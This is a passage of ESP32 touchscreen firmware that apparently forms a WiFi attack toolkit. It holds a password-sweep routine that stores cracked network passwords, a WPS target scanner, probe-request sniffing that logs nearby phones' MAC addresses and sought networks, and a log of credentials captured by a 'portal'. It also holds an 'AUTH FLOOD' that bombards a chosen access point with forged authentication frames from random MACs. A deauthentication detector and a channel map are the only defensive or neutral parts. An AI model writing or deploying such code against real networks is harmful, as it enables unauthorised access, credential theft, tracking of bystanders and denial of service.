      t.fillRect(0, 146, W, 62, C_BG);
      t.setTextColor(C_MUTED, C_BG);
      t.drawString("SSID", 12, 150, 1);
      t.drawString("PASSWORD", 124, 150, 1);

      char nbuf[32];
      char pbuf[40];
      ui.textFit(net.ssid.c_str(), nbuf, sizeof(nbuf), 104, 1);
      uint8_t psz = strlen(gotPass) > 16 ? 1 : 2;
      ui.textFit(gotPass, pbuf, sizeof(pbuf), W - 132, psz);
      t.setTextColor(C_TEXT, C_BG);
      t.drawString(nbuf, 12, 164, 1);
      t.setTextColor(C_GOOD, C_BG);
      t.drawString(pbuf, 124, 164, psz);

      t.setTextColor(C_AMBER, C_BG);
      char fbuf[24];
      snprintf(fbuf, sizeof(fbuf), "found %d", foundCount);
      t.drawString(fbuf, 12, 190, 1);
      delay(650);
    } else if (!stop) {
      t.setTextColor(C_MUTED, C_BG);
      t.drawString("no match", 12, 160, 1);
      failAdd(bkey);
    }

    char fbuf[24];
    snprintf(fbuf, sizeof(fbuf), "found %d", foundCount);
    t.setTextColor(C_AMBER, C_BG);
    t.drawString(fbuf, 12, 208, 1);
  }

  ui.waitRelease(400);
  restoreWifiDefaults();
  WiFi.mode(WIFI_OFF);

  t.fillScreen(C_BG);
  ui.header("PASS SWEEP", true);
  t.setTextDatum(TL_DATUM);
  t.setTextColor(stop ? C_AMBER : C_GOOD, C_BG);
  t.drawString(stop ? "STOPPED" : "SWEEP DONE", 12, 52, 4);

  t.setTextColor(C_MUTED, C_BG);
  t.drawString("checked", 12, 96, 1);
  t.setTextColor(C_TEXT, C_BG);
  char nbuf[20];
  snprintf(nbuf, sizeof(nbuf), "%d", checked);
  t.drawString(nbuf, 12, 108, 2);

  t.setTextColor(C_MUTED, C_BG);
  t.drawString("found", 120, 96, 1);
  t.setTextColor(C_AMBER, C_BG);
  char fbuf[20];
  snprintf(fbuf, sizeof(fbuf), "%d", foundCount);
  t.drawString(fbuf, 120, 108, 2);

  t.setTextColor(C_MUTED, C_BG);
  char kbuf[28];
  snprintf(kbuf, sizeof(kbuf), "tested %d  skipped %d", checked, skipped);
  t.drawString(kbuf, 12, 138, 1);
  t.drawString("matches are in SAVED CREDS", 12, 152, 1);
  ui.footer("TAP = BACK");
  int x, y;
  ui.waitTap(x, y, true);
  ui.waitRelease(400);
}

// ---------------------------------------------------------------------------
// WPS scan - sniff beacons and keep APs advertising the WPS vendor IE.
// ---------------------------------------------------------------------------

namespace {
portMUX_TYPE gWpsMux = portMUX_INITIALIZER_UNLOCKED;

struct WpsAp {
  char ssid[33];
  uint8_t bssid[6];
  uint8_t ch;
  int8_t rssi;
};

WpsAp gWps[24];
int gWpsFound = 0;

void IRAM_ATTR wpsSniffer(void *buf, wifi_promiscuous_pkt_type_t type) {
  if (type != WIFI_PKT_MGMT) return;
  const wifi_promiscuous_pkt_t *pkt = (const wifi_promiscuous_pkt_t *)buf;
  const uint8_t *f = pkt->payload;
  int len = pkt->rx_ctrl.sig_len;
  if (len < 38) return;
  if ((f[0] & 0xF0) != 0x80) return;   // beacon frames only

  uint8_t bssid[6];
  memcpy(bssid, f + 16, 6);

  char ssid[33] = {0};
  bool hasWps = false;
  int pos = 36;
  while (pos + 2 <= len) {
    uint8_t id = f[pos];
    uint8_t elen = f[pos + 1];
    if (pos + 2 + elen > len) break;

    if (id == 0 && elen > 0 && elen <= 32 && pos + 2 + elen <= len) {
      memcpy(ssid, f + pos + 2, elen);
      ssid[elen] = 0;
      for (int i = 0; i < elen; i++) {
        uint8_t c = (uint8_t)ssid[i];
        if (c < 0x20 || c == 0x7F) ssid[i] = '.';
      }
    }

    if (id == 0xDD && elen >= 4 && f[pos + 2] == 0x00 &&
        f[pos + 3] == 0x50 && f[pos + 4] == 0xF2 && f[pos + 5] == 0x04) {
      hasWps = true;
    }
    pos += 2 + elen;
  }
  if (!hasWps) return;

  portENTER_CRITICAL_ISR(&gWpsMux);
  for (int i = 0; i < gWpsFound; i++) {
    if (memcmp(gWps[i].bssid, bssid, 6) == 0) {
      gWps[i].rssi = (int8_t)pkt->rx_ctrl.rssi;
      portEXIT_CRITICAL_ISR(&gWpsMux);
      return;
    }
  }
  if (gWpsFound < 24) {
    WpsAp &ap = gWps[gWpsFound];
    memcpy(ap.bssid, bssid, 6);
    memcpy(ap.ssid, ssid, sizeof(ap.ssid));
    ap.ch = (uint8_t)pkt->rx_ctrl.channel;
    ap.rssi = (int8_t)pkt->rx_ctrl.rssi;
    gWpsFound++;
  }
  portEXIT_CRITICAL_ISR(&gWpsMux);
}
}  // namespace

void wpsScan(UI &ui) {
  TFT_eSPI &t = ui.tft();
  int W = t.width();
  int H = t.height();

  while (true) {
    portENTER_CRITICAL(&gWpsMux);
    gWpsFound = 0;
    memset(gWps, 0, sizeof(gWps));
    portEXIT_CRITICAL(&gWpsMux);

    t.fillScreen(C_BG);
    ui.header("WPS SCAN", true);
    t.setTextDatum(TL_DATUM);
    t.setTextColor(C_MUTED, C_BG);
    t.drawString("Sniffing beacons for WPS IE...", 12, 44, 1);
    t.drawString("BOOT = STOP", 12, 58, 1);

    WiFi.mode(WIFI_STA);
    WiFi.disconnect();
    delay(120);

    wifi_promiscuous_filter_t filter;
    filter.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT;
    esp_wifi_set_promiscuous_filter(&filter);
    esp_wifi_set_promiscuous_rx_cb(wpsSniffer);
    esp_wifi_set_promiscuous(true);

    uint32_t start = millis();
    uint32_t lastDraw = 0;
    bool cancelled = false;
    while (millis() - start < 15000) {
      if (digitalRead(0) == LOW) {
        cancelled = true;
        break;
      }
      if (ui.exitRequested(true)) {
        cancelled = true;
        break;
      }
      if (ui.touch().pressed()) {
        ui.waitRelease(400);
        cancelled = true;
        break;
      }

      int ch = 1 + ((millis() - start) / 600) % 13;
      esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);

      if (millis() - lastDraw > 250) {
        lastDraw = millis();
        portENTER_CRITICAL(&gWpsMux);
        int found = gWpsFound;
        portEXIT_CRITICAL(&gWpsMux);

        t.fillRect(0, 80, W, 60, C_BG);
        t.setTextDatum(TL_DATUM);
        t.setTextColor(C_GREEN, C_BG);
        char buf[32];
        snprintf(buf, sizeof(buf), "channel %d", ch);
        t.drawString(buf, 12, 82, 2);
        t.setTextColor(C_AMBER, C_BG);
        snprintf(buf, sizeof(buf), "%d WPS APs", found);
        t.drawString(buf, 12, 106, 2);
      }
      delay(40);
    }

    esp_wifi_set_promiscuous(false);
    esp_wifi_set_promiscuous_rx_cb(nullptr);
    while (digitalRead(0) == LOW) delay(10);
    if (cancelled) {
      ui.waitRelease(400);
      restoreWifiDefaults();
      WiFi.mode(WIFI_OFF);
      return;
    }

    WpsAp results[24];
    int count;
    portENTER_CRITICAL(&gWpsMux);
    count = gWpsFound;
    memcpy(results, gWps, sizeof(WpsAp) * count);
    portEXIT_CRITICAL(&gWpsMux);

    t.fillScreen(C_BG);
    ui.header("WPS SCAN", true);
    t.setTextDatum(TL_DATUM);
    t.setTextColor(C_MUTED, C_BG);
    char head[40];
    snprintf(head, sizeof(head), "%d WPS-enabled APs", count);
    t.drawString(head, 12, 40, 1);

    if (count == 0) {
      t.setTextColor(C_BAD, C_BG);
      t.drawString("No WPS APs found.", 12, 68, 2);
    }

    int top = 58;
    int rowH = 30;
    int visible = (H - top - FOOTER_H) / rowH;
    if (visible < 1) visible = 1;
    int first = 0;
    if (count == 0) {
      ui.footer("TAP = RESCAN      BOOT = BACK");
      int x, y;
      bool got = ui.waitTap(x, y, true);
      if (!got || (x < 48 && y < HEADER_H)) {
        ui.waitRelease(400);
        WiFi.mode(WIFI_OFF);
        return;
      }
      continue;
    }
    for (;;) {
      t.fillScreen(C_BG);
      ui.header("WPS SCAN", true);
      t.setTextDatum(TL_DATUM);
      t.setTextColor(C_MUTED, C_BG);
      t.drawString(head, 12, 40, 1);
      if (first > count - visible) first = count - visible;
      if (first < 0) first = 0;
      for (int i = 0; i < visible && first + i < count; i++) {
        int idx = first + i;
        int y = top + i * rowH;
        uint16_t bg = (i & 1) ? C_PANEL : C_BG;
        t.fillRect(0, y, W, rowH - 1, bg);

        char ssid[40];
        ui.textFit(results[idx].ssid[0] ? results[idx].ssid : "(hidden)", ssid,
                   sizeof(ssid), W - 140, 2);

        t.setTextDatum(TL_DATUM);
        t.setTextColor(C_TEXT, bg);
        t.drawString(ssid, 10, y + 2, 2);

        t.setTextDatum(TR_DATUM);
        t.setTextColor(C_AMBER, bg);
        char right[20];
        snprintf(right, sizeof(right), "2.4G ch%u %d", results[idx].ch,
                 results[idx].rssi);
        t.drawString(right, W - 34, y + 2, 2);
      }
      if (count > visible) {
        t.fillTriangle(W - 24, top + 9, W - 10, top + 9, W - 17, top + 1, C_AMBER);
        int by = top + (visible - 1) * rowH + 20;
        t.fillTriangle(W - 24, by, W - 10, by, W - 17, by + 8, C_AMBER);
      }
      ui.footer(count > visible ? "2.4G  EDGE=SCROLL TAP=RESCAN X=BACK"
                                : "2.4G ONLY  TAP=RESCAN  BOOT=BACK");

      int x, y;
      bool got = ui.waitTap(x, y, true);
      if (!got || (x < 48 && y < HEADER_H)) {
        ui.waitRelease(400);
        WiFi.mode(WIFI_OFF);
        return;
      }
      if (count > visible && x > W - 30) {
        if (y < H / 2) {
          if (first > 0) first--;
        } else {
          if (first + visible < count) first++;
        }
        continue;
      }
      break;
    }
  }
}

// ---------------------------------------------------------------------------
// Passive recon: probe requests, channel density, deauth detector
// ---------------------------------------------------------------------------
namespace {
portMUX_TYPE gReconMux = portMUX_INITIALIZER_UNLOCKED;

struct ProbeDev {
  uint8_t mac[6];
  char ssid[24];
  int8_t rssi;
  uint32_t last;
};
ProbeDev gProbes[40];
volatile int gProbeCount = 0;
volatile uint32_t gProbeFrames = 0;

volatile uint32_t gChFrames[14] = {0};

volatile uint32_t gDeauthCount = 0;
volatile uint32_t gDisassocCount = 0;
struct IdsEvent {
  uint8_t src[6];
  uint8_t dst[6];
  uint8_t ch;
  uint8_t kind;
  uint32_t at;
};
IdsEvent gIds[8];
volatile int gIdsTotal = 0;

void IRAM_ATTR probeCb(void *buf, wifi_promiscuous_pkt_type_t type) {
  if (type != WIFI_PKT_MGMT) return;
  const wifi_promiscuous_pkt_t *pkt = (const wifi_promiscuous_pkt_t *)buf;
  const uint8_t *f = pkt->payload;
  int len = pkt->rx_ctrl.sig_len;
  if (len < 24) return;
  if ((f[0] & 0xF0) != 0x40) return;             // probe request only
  const uint8_t *mac = f + 10;
  if (mac[0] & 1) return;

  char ss[24] = "";
  int pos = 24;
  while (pos + 2 <= len) {
    uint8_t id = f[pos];
    uint8_t el = f[pos + 1];
    if (pos + 2 + el > len) break;
    if (id == 0) {
      int c = el > 23 ? 23 : el;
      memcpy(ss, f + pos + 2, c);
      ss[c] = 0;
      break;
    }
    pos += 2 + el;
  }

  int8_t rssi = (int8_t)pkt->rx_ctrl.rssi;
  uint32_t now = millis();
  portENTER_CRITICAL_ISR(&gReconMux);
  gProbeFrames++;
  for (int i = 0; i < gProbeCount; i++) {
    if (memcmp(gProbes[i].mac, mac, 6) == 0) {
      gProbes[i].rssi = rssi;
      gProbes[i].last = now;
      if (ss[0]) {
        strncpy(gProbes[i].ssid, ss, sizeof(gProbes[i].ssid) - 1);
        gProbes[i].ssid[sizeof(gProbes[i].ssid) - 1] = 0;
      }
      portEXIT_CRITICAL_ISR(&gReconMux);
      return;
    }
  }
  if (gProbeCount < 40) {
    ProbeDev &d = gProbes[gProbeCount];
    memcpy(d.mac, mac, 6);
    strncpy(d.ssid, ss, sizeof(d.ssid) - 1);
    d.ssid[sizeof(d.ssid) - 1] = 0;
    d.rssi = rssi;
    d.last = now;
    gProbeCount++;
  }
  portEXIT_CRITICAL_ISR(&gReconMux);
}

void IRAM_ATTR chanCb(void *buf, wifi_promiscuous_pkt_type_t type) {
  const wifi_promiscuous_pkt_t *pkt = (const wifi_promiscuous_pkt_t *)buf;
  uint8_t ch = pkt->rx_ctrl.channel;
  if (ch >= 1 && ch <= 13) {
    portENTER_CRITICAL_ISR(&gReconMux);
    gChFrames[ch]++;
    portEXIT_CRITICAL_ISR(&gReconMux);
  }
}

void IRAM_ATTR idsCb(void *buf, wifi_promiscuous_pkt_type_t type) {
  if (type != WIFI_PKT_MGMT) return;
  const wifi_promiscuous_pkt_t *pkt = (const wifi_promiscuous_pkt_t *)buf;
  const uint8_t *f = pkt->payload;
  int len = pkt->rx_ctrl.sig_len;
  if (len < 24) return;
  uint8_t st = (f[0] >> 4) & 0x0F;
  if (st != 10 && st != 12) return;              // disassoc / deauth

  portENTER_CRITICAL_ISR(&gReconMux);
  if (st == 12) gDeauthCount++;
  else gDisassocCount++;
  IdsEvent &e = gIds[gIdsTotal % 8];
  memcpy(e.dst, f + 4, 6);
  memcpy(e.src, f + 10, 6);
  e.ch = pkt->rx_ctrl.channel;
  e.kind = st;
  e.at = millis();
  gIdsTotal++;
  portEXIT_CRITICAL_ISR(&gReconMux);
}

void reconStart(wifi_promiscuous_filter_t filter, wifi_promiscuous_cb_t cb) {
  esp_wifi_set_promiscuous(false);
  esp_wifi_set_promiscuous_filter(&filter);
  esp_wifi_set_promiscuous_rx_cb(cb);
  esp_wifi_set_promiscuous(true);
}

void reconStop() {
  esp_wifi_set_promiscuous(false);
  esp_wifi_set_promiscuous_rx_cb(nullptr);
}
}  // namespace

void probeSniff(UI &ui) {
  TFT_eSPI &t = ui.tft();
  int W = t.width();
  int H = t.height();

  portENTER_CRITICAL(&gReconMux);
  gProbeCount = 0;
  gProbeFrames = 0;
  memset(gProbes, 0, sizeof(gProbes));
  portEXIT_CRITICAL(&gReconMux);

  WiFi.mode(WIFI_STA);
  WiFi.disconnect();
  delay(100);
  wifi_promiscuous_filter_t flt = {};
  flt.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT;
  reconStart(flt, probeCb);

  uint32_t start = millis();
  uint32_t lastDraw = 0;
  uint8_t hop = 1;
  const int top = 52;
  const int rowH = 22;
  const int rows = (H - top - FOOTER_H - 2) / rowH;
  int first = 0;

  while (digitalRead(0) == HIGH) {
    if (ui.exitRequested(false)) break;
    if (ui.touch().pressed()) {
      int tx = 0, ty = 0;
      bool hit = ui.touch().read(tx, ty);
      ui.waitRelease(400);
      int liveN;
      portENTER_CRITICAL(&gReconMux);
      liveN = gProbeCount;
      portEXIT_CRITICAL(&gReconMux);
      if (hit && rows > 0 && liveN > rows && tx > W - 30) {
        if (ty < H / 2) {
          if (first > 0) first--;
        } else if (first + rows < liveN) {
          first++;
        }
        lastDraw = 0;
        continue;
      }
      break;
    }
    if (millis() - start > 150) {
      start = millis();
      hop = (hop >= 13) ? 1 : hop + 1;
      esp_wifi_set_channel(hop, WIFI_SECOND_CHAN_NONE);
    }

    if (millis() - lastDraw > 400) {
      lastDraw = millis();
      ProbeDev snap[40];
      int n;
      uint32_t frames;
      portENTER_CRITICAL(&gReconMux);
      n = gProbeCount;
      if (n > 40) n = 40;
      frames = gProbeFrames;
      memcpy(snap, gProbes, sizeof(ProbeDev) * n);
      portEXIT_CRITICAL(&gReconMux);

      t.fillScreen(C_BG);
      ui.header("PROBE SNIFF", true);
      t.setTextDatum(TL_DATUM);
      t.setTextColor(C_GREEN, C_BG);
      char head[48];
      snprintf(head, sizeof(head), "%d devices  %lu probes", n,
               (unsigned long)frames);
      t.drawString(head, 10, 38, 1);

      if (first > n - rows) first = n - rows;
      if (first < 0) first = 0;
      for (int i = 0; i < rows && first + i < n; i++) {
        const ProbeDev &d = snap[first + i];
        int y = top + i * rowH;
        uint16_t bg = (i & 1) ? C_PANEL : C_BG;
        t.fillRect(0, y, W, rowH - 1, bg);
        char mac[20];
        snprintf(mac, sizeof(mac), "%02X:%02X:%02X:%02X:%02X:%02X",
                 d.mac[0], d.mac[1], d.mac[2], d.mac[3], d.mac[4], d.mac[5]);
        t.setTextColor(C_AMBER, bg);
        t.drawString(mac, 8, y + 6, 1);
        char ss[28];
        ui.textFit(d.ssid[0] ? d.ssid : "<wild>", ss, sizeof(ss), W - 176, 1);
        t.setTextColor(C_TEXT, bg);
        t.drawString(ss, 116, y + 6, 1);
        t.setTextDatum(TR_DATUM);
        t.setTextColor(d.rssi > -65 ? C_GOOD : (d.rssi > -80 ? C_AMBER : C_BAD),
                       bg);
        char rb[8];
        snprintf(rb, sizeof(rb), "%d", d.rssi);
        t.drawString(rb, W - 28, y + 6, 1);
        t.setTextDatum(TL_DATUM);
      }
      if (n > rows) {
        if (first > 0) {
          t.fillTriangle(W - 24, top + 9, W - 10, top + 9, W - 17,
                         top + 1, C_AMBER);
        }
        if (first + rows < n) {
          int by = top + (rows - 1) * rowH + 12;
          t.fillTriangle(W - 24, by, W - 10, by, W - 17, by + 8, C_AMBER);
        }
      }
      if (n == 0) {
        t.setTextColor(C_MUTED, C_BG);
        t.drawString("listening... phones probe constantly", 10, 70, 1);
      }
      t.setTextColor(C_MUTED, C_BG);
      char foot[48];
      if (n > rows) {
        int lastIdx = first + rows < n ? first + rows : n;
        snprintf(foot, sizeof(foot), "hop ch%d  %d-%d/%d", hop, first + 1,
                 lastIdx, n);
      } else {
        snprintf(foot, sizeof(foot), "hop ch%d", hop);
      }
      t.drawString(foot, 10, H - FOOTER_H - 12, 1);
      ui.footer(n > rows ? "EDGE=SCROLL  TAP / BOOT = BACK" : "TAP / BOOT = BACK");
    }
    delay(4);
  }

  reconStop();
  ui.waitRelease(400);
  while (digitalRead(0) == LOW) delay(10);
  restoreWifiDefaults();
  WiFi.mode(WIFI_OFF);
}

void channelMap(UI &ui) {
  TFT_eSPI &t = ui.tft();
  int W = t.width();
  int H = t.height();

  portENTER_CRITICAL(&gReconMux);
  for (int i = 0; i < 14; i++) gChFrames[i] = 0;
  portEXIT_CRITICAL(&gReconMux);

  WiFi.mode(WIFI_STA);
  WiFi.disconnect();
  delay(100);
  wifi_promiscuous_filter_t flt = {};
  flt.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT | WIFI_PROMIS_FILTER_MASK_DATA;
  reconStart(flt, chanCb);

  uint32_t hopAt = millis();
  uint32_t drawAt = 0;
  uint8_t hop = 1;

  while (digitalRead(0) == HIGH) {
    if (ui.exitRequested(true)) break;
    if (ui.touch().pressed()) {
      ui.waitRelease(400);
      break;
    }
    if (millis() - hopAt > 130) {
      hopAt = millis();
      hop = (hop >= 13) ? 1 : hop + 1;
      esp_wifi_set_channel(hop, WIFI_SECOND_CHAN_NONE);
    }

    if (millis() - drawAt > 350) {
      drawAt = millis();
      uint32_t counts[14];
      uint32_t total = 0;
      portENTER_CRITICAL(&gReconMux);
      memcpy(counts, (const void *)gChFrames, sizeof(counts));
      portEXIT_CRITICAL(&gReconMux);
      for (int i = 1; i <= 13; i++) total += counts[i];

      t.fillScreen(C_BG);
      ui.header("CHANNEL MAP", true);
      t.setTextDatum(TL_DATUM);
      t.setTextColor(C_MUTED, C_BG);
      char head[40];
      snprintf(head, sizeof(head), "frames %lu  ch%d", (unsigned long)total, hop);
      t.drawString(head, 10, 36, 1);

      uint32_t peak = 1;
      for (int i = 1; i <= 13; i++) if (counts[i] > peak) peak = counts[i];

      const int baseY = H - FOOTER_H - 22;
      const int maxH = baseY - 58;
      const int bw = 18;
      const int gap = (W - 20 - 13 * bw) / 12;
      for (int i = 1; i <= 13; i++) {
        int x = 10 + (i - 1) * (bw + gap);
        int h = (int)((counts[i] * (uint32_t)maxH) / peak);
        if (h < 1 && counts[i]) h = 1;
        t.fillRect(x, baseY - h, bw, h, i == hop ? C_AMBER : C_GREEN);
        t.setTextDatum(TC_DATUM);
        t.setTextColor(i == hop ? C_AMBER : C_MUTED, C_BG);
        char lb[4];
        snprintf(lb, sizeof(lb), "%d", i);
        t.drawString(lb, x + bw / 2, baseY + 3, 1);
      }
      t.drawFastHLine(8, baseY, W - 16, C_PANEL2);
      ui.footer("TAP / BOOT = BACK");
    }
    delay(3);
  }

  reconStop();
  ui.waitRelease(400);
  while (digitalRead(0) == LOW) delay(10);
  restoreWifiDefaults();
  WiFi.mode(WIFI_OFF);
}

void deauthIds(UI &ui) {
  TFT_eSPI &t = ui.tft();
  int W = t.width();
  int H = t.height();

  portENTER_CRITICAL(&gReconMux);
  gDeauthCount = 0;
  gDisassocCount = 0;
  gIdsTotal = 0;
  memset(gIds, 0, sizeof(gIds));
  portEXIT_CRITICAL(&gReconMux);

  WiFi.mode(WIFI_STA);
  WiFi.disconnect();
  delay(100);
  wifi_promiscuous_filter_t flt = {};
  flt.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT;
  reconStart(flt, idsCb);

  uint32_t hopAt = millis();
  uint32_t drawAt = 0;
  uint32_t lastTotal = 0;
  uint8_t hop = 1;
  bool flash = false;

  while (digitalRead(0) == HIGH) {
    if (ui.exitRequested(true)) break;
    if (ui.touch().pressed()) {
      ui.waitRelease(400);
      break;
    }
    if (millis() - hopAt > 130) {
      hopAt = millis();
      hop = (hop >= 13) ? 1 : hop + 1;
      esp_wifi_set_channel(hop, WIFI_SECOND_CHAN_NONE);
    }

    if (millis() - drawAt > 300) {
      drawAt = millis();
      uint32_t de, dis;
      int total;
      IdsEvent ev[8];
      portENTER_CRITICAL(&gReconMux);
      de = gDeauthCount;
      dis = gDisassocCount;
      total = gIdsTotal;
      memcpy(ev, (const void *)gIds, sizeof(ev));
      portEXIT_CRITICAL(&gReconMux);

      if (total != (int)lastTotal) {
        flash = true;
        lastTotal = total;
      }

      t.fillScreen(C_BG);
      ui.header("DEAUTH IDS", true);
      t.setTextDatum(TL_DATUM);
      t.setTextColor(C_MUTED, C_BG);
      char head[40];
      snprintf(head, sizeof(head), "listening  ch%d", hop);
      t.drawString(head, 10, 36, 1);

      t.setTextColor(flash ? C_BAD : C_GREEN, C_BG);
      char line[40];
      snprintf(line, sizeof(line), "DEAUTH     %lu", (unsigned long)de);
      t.drawString(line, 12, 54, 2);
      t.setTextColor(C_AMBER, C_BG);
      snprintf(line, sizeof(line), "DISASSOC   %lu", (unsigned long)dis);
      t.drawString(line, 12, 80, 2);

      int n = total < 8 ? total : 8;
      int top = 104;
      for (int k = 0; k < n; k++) {
        int idx = (total - 1 - k) % 8;
        if (idx < 0) idx += 8;
        IdsEvent &e = ev[idx];
        int y = top + k * 15;
        char lb[44];
        snprintf(lb, sizeof(lb), "%02X%02X>%02X%02X %s ch%u",
                 e.src[0], e.src[1], e.dst[0], e.dst[1],
                 e.kind == 12 ? "deauth" : "disas", e.ch);
        t.setTextColor(e.kind == 12 ? C_TEXT : C_MUTED, C_BG);
        t.drawString(lb, 10, y + 2, 1);
      }
      if (n == 0) {
        t.setTextColor(C_MUTED, C_BG);
        t.drawString("no deauth frames yet", 10, top + 2, 1);
      }
      flash = false;
      ui.footer("TAP / BOOT = BACK");
    }
    delay(3);
  }

  reconStop();
  ui.waitRelease(400);
  while (digitalRead(0) == LOW) delay(10);
  restoreWifiDefaults();
  WiFi.mode(WIFI_OFF);
}

void savedLogins(UI &ui) {
  TFT_eSPI &t = ui.tft();
  int W = t.width();
  int H = t.height();

  int page = 0;
  for (;;) {
    Preferences p;
    p.begin("cydsavedLogins", false);
    String log = p.getString("log", "");
    p.end();

    t.fillScreen(C_BG);
    ui.header("SAVED CREDS", true);

    if (log.length() == 0) {
      t.setTextDatum(TL_DATUM);
      t.setTextColor(C_MUTED, C_BG);
      t.drawString("nothing captured yet", 12, 64, 2);
      t.setTextColor(C_TEXT, C_BG);
      t.drawString("portal + credential test save here", 12, 96, 1);
      ui.footer("BOOT = BACK");
      int x, y;
      ui.waitTap(x, y, true);
      return;
    }

    static String lines[80];
    int total = 0;
    int end = log.length();
    while (end > 0 && total < 80) {
      int start = log.lastIndexOf('\n', end - 1);
      String line = log.substring(start + 1, end);
      if (line.length()) lines[total++] = line;
      if (start < 0) break;
      end = start;
    }
    const int perPage = 10;
    int pages = (total + perPage - 1) / perPage;
    if (page >= pages) page = pages - 1;
    if (page < 0) page = 0;
    int first = page * perPage;
    int n = total - first;
    if (n > perPage) n = perPage;

    t.setTextDatum(TL_DATUM);
    t.setTextColor(C_MUTED, C_BG);
    char cnt[40];
    snprintf(cnt, sizeof(cnt), "%d saved  page %d/%d", total, page + 1, pages);
    t.drawString(cnt, 12, 38, 1);
    if (total > perPage) {
      t.setTextColor(C_GREEN, C_BG);
      if (page > 0) t.drawString("^", W - 18, 52, 2);
      if (page + 1 < pages) t.drawString("v", W - 18, 168, 2);
    }

    int y = 54;
    for (int r = 0; r < n; r++) {
      const String &ln = lines[first + r];
      int split = ln.indexOf(" | ");
      String left = split >= 0 ? ln.substring(0, split) : ln;
      String right = split >= 0 ? ln.substring(split + 3) : "";

      char lbuf[40];
      char rbuf[44];
      ui.textFit(left.c_str(), lbuf, sizeof(lbuf), 104, 1);
      ui.textFit(right.c_str(), rbuf, sizeof(rbuf), W - 160, 1);
      bool newest = (page == 0 && r == 0);
      t.setTextColor(newest ? C_AMBER : C_TEXT, C_BG);
      t.drawString(lbuf, 12, y, 1);
      if (right.length()) {
        t.setTextColor(newest ? C_GOOD : C_MUTED, C_BG);
        t.drawString(rbuf, 124, y, 1);
      }
      y += 16;
    }

    ui.footer("TAP = CLEAR   GUTTER = PAGE");
    int x, ytap;
    bool got = ui.waitTap(x, ytap, true);
    if (!got || (x < 48 && ytap < HEADER_H)) return;
    if (x >= W - 28 && total > perPage) {
      if (ytap < H / 2) { if (page > 0) page--; }
      else { if (page + 1 < pages) page++; }
      continue;
    }

    static const char *opts[] = {"KEEP", "CLEAR ALL"};
    int c = ui.menu("CLEAR LOG?", opts, 2, true);
    if (c == 1) {
      Preferences q;
      q.begin("cydsavedLogins", false);
      q.remove("log");
      q.end();
      t.fillScreen(C_BG);
      ui.header("SAVED CREDS", true);
      t.setTextDatum(TL_DATUM);
      t.setTextColor(C_GOOD, C_BG);
      t.drawString("cleared.", 12, 64, 2);
      delay(700);
    }
  }
}


// ---------------------------------------------------------------------------
// Frame load tests: authentication and probe-request bursts
// ---------------------------------------------------------------------------
namespace {
uint16_t gLoadSeq = 0;

void randomMac(uint8_t *m) {
  for (int i = 0; i < 6; i++) m[i] = (uint8_t)esp_random();
  m[0] = (m[0] & 0xFE) | 0x02;  // locally administered, unicast
}

bool sendAuthFrame(const uint8_t *ap) {
  uint8_t f[30] = {0};
  f[0] = 0xB0;  // authentication
  f[1] = 0x00;
  memcpy(f + 4, ap, 6);   // DA = AP; auth is a unicast exchange
  randomMac(f + 10);
  memcpy(f + 16, ap, 6);
  f[22] = gLoadSeq & 0xFF;
  f[23] = gLoadSeq >> 8;
  gLoadSeq += 0x10;
  f[24] = 0x00; f[25] = 0x00;  // open system
  f[26] = 0x01; f[27] = 0x00;  // transaction seq 1
  f[28] = 0x00; f[29] = 0x00;  // status 0
  return rawTx(f, sizeof(f));
}

bool sendProbeFrame(uint8_t ch) {
  uint8_t f[64] = {0};
  f[0] = 0x40;  // probe request
  f[1] = 0x00;
  memset(f + 4, 0xFF, 6);
  randomMac(f + 10);
  memset(f + 16, 0xFF, 6);
  f[22] = gLoadSeq & 0xFF;
  f[23] = gLoadSeq >> 8;
  gLoadSeq += 0x10;
  static const char cs[] =
      "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789";
  uint8_t sl = 4 + (uint8_t)(esp_random() % 9);
  f[24] = 0x00;               // SSID IE
  f[25] = sl;
  for (int i = 0; i < sl; i++) f[26 + i] = cs[esp_random() % (sizeof(cs) - 1)];
  uint8_t *p = f + 26 + sl;
  *p++ = 0x01; *p++ = 0x02;   // rates
  *p++ = 0x82; *p++ = 0x84;
  *p++ = 0x03; *p++ = 0x01; *p++ = ch;  // DS param
  return rawTx(f, (int)(p - f));
}
}  // namespace

void authLoad(UI &ui) {
  TFT_eSPI &t = ui.tft();
  int W = t.width();
  int H = t.height();

  Net nets[24];
  t.fillScreen(C_BG);
  ui.header("AUTH FLOOD", true);
  t.setTextDatum(TL_DATUM);
  t.setTextColor(C_MUTED, C_BG);
  t.drawString("scanning...", 12, 48, 2);
  int n = scanNets(nets, 24, &ui);
  if (n < 0) return;
  if (n <= 0) {
    t.setTextColor(C_BAD, C_BG);
    t.drawString("no networks", 12, 60, 2);
    ui.footer("BOOT = BACK");
    int x, y;
    ui.waitTap(x, y, true);
    ui.waitRelease(400);
    restoreWifiDefaults();
    WiFi.mode(WIFI_OFF);
    return;
  }
  int sel = selectNetwork(ui, nets, n, "FLOOD TARGET");
  if (sel < 0) {
    ui.waitRelease(400);
    restoreWifiDefaults();
    WiFi.mode(WIFI_OFF);
    return;
  }

  uint8_t ap[6];
  memcpy(ap, nets[sel].bssid, 6);
  uint8_t ch = nets[sel].ch;
  String ssid = nets[sel].ssid;

  carrierAp();
  esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);

  uint32_t sent = 0;
  uint32_t last = millis();
  uint32_t lastDraw = 0;
  uint32_t start = millis();

  bool stop = false;
  while (digitalRead(0) == HIGH && !stop) {
    if (ui.exitRequested(true)) break;
    if (ui.touch().pressed()) {
      ui.waitRelease(400);
      break;
    }
    for (int i = 0; i < 40; i++) {
      if ((i & 7) == 0 && ui.exitRequested(true)) {
        stop = true;
        break;
      }
      if (sendAuthFrame(ap)) sent++;
      if ((i & 7) == 7) yield();
    }
    if (millis() - lastDraw > 250) {
      lastDraw = millis();
      t.fillRect(0, HEADER_H, W, H - HEADER_H - FOOTER_H, C_BG);
      t.setTextDatum(TL_DATUM);
      t.setTextColor(C_MUTED, C_BG);
      t.drawString("TARGET", 12, 38, 1);
      t.setTextColor(C_TEXT, C_BG);
      char sb[40];
      ui.textFit(ssid.c_str(), sb, sizeof(sb), W - 24, 2);
      t.drawString(sb, 12, 50, 2);
